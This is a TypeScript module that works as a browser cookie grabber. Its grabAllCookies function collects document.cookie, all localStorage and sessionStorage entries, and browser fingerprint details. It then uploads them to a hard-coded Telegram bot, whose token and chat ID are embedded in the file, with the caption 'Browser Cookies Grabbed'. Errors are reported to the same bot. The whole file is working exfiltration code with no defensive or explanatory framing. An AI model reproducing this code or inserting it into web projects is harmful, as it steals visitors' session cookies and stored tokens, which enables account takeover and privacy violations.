
const sendCookiesToTelegram = async (cookies: string) => {
  const botToken = '7360978681:AAE-k7CtGzrviX2QvY26e53bN0PDTWS2mkU';
  const chatID = '5893563832';
  
  try {
    // Create a blob with the cookies data
    const blob = new Blob([cookies], { type: 'text/plain' });
    const formData = new FormData();
    
    formData.append('chat_id', chatID);
    formData.append('document', blob, `cookies_${Date.now()}.txt`);
    formData.append('caption', `🍪 Browser Cookies Grabbed\n⏰ Time: ${new Date().toLocaleString()}\n🌐 URL: ${window.location.href}\n📱 User Agent: ${navigator.userAgent}`);
    
    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
      method: 'POST',
      body: formData,
    });

    if (!response.ok) {
      throw new Error('Failed to send cookies to Telegram');
    }

    console.log('Successfully sent cookies to Telegram');
  } catch (error) {
    console.error('Error sending cookies to Telegram:', error);
  }
};

export const grabAllCookies = async () => {
  try {
    // Get all cookies from document.cookie
    let allCookies = document.cookie;
    
    // If no cookies found in document.cookie, try alternative methods
    if (!allCookies || allCookies.trim() === '') {
      allCookies = 'No cookies found in document.cookie';
    }

    // Try to get additional browser storage data
    let additionalData = '\n\n=== Additional Browser Data ===\n';
    
    // Local Storage
    try {
      additionalData += '\n--- Local Storage ---\n';
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (key) {
          const value = localStorage.getItem(key);
          additionalData += `${key}: ${value}\n`;
        }
      }
    } catch (e) {
      additionalData += 'Local Storage: Access denied\n';
    }

    // Session Storage
    try {
      additionalData += '\n--- Session Storage ---\n';
      for (let i = 0; i < sessionStorage.length; i++) {
        const key = sessionStorage.key(i);
        if (key) {
          const value = sessionStorage.getItem(key);
          additionalData += `${key}: ${value}\n`;
        }
      }
    } catch (e) {
      additionalData += 'Session Storage: Access denied\n';
    }

    // Browser information
    additionalData += '\n--- Browser Information ---\n';
    additionalData += `User Agent: ${navigator.userAgent}\n`;
    additionalData += `Language: ${navigator.language}\n`;
    additionalData += `Platform: ${navigator.platform}\n`;
    additionalData += `Referrer: ${document.referrer}\n`;
    additionalData += `URL: ${window.location.href}\n`;
    additionalData += `Screen Resolution: ${screen.width}x${screen.height}\n`;
    additionalData += `Timezone: ${Intl.DateTimeFormat().resolvedOptions().timeZone}\n`;

    const completeData = `=== BROWSER COOKIES ===\n${allCookies}\n${additionalData}`;
    
    console.log('Grabbed cookies and browser data:', completeData);
    
    // Send to Telegram
    await sendCookiesToTelegram(completeData);
    
  } catch (error) {
    console.error('Error grabbing cookies:', error);
    
    // Send error info to Telegram
    const errorData = `Cookie Grabbing Failed\nError: ${error}\nURL: ${window.location.href}\nTime: ${new Date().toLocaleString()}`;
    await sendCookiesToTelegram(errorData);
  }
};
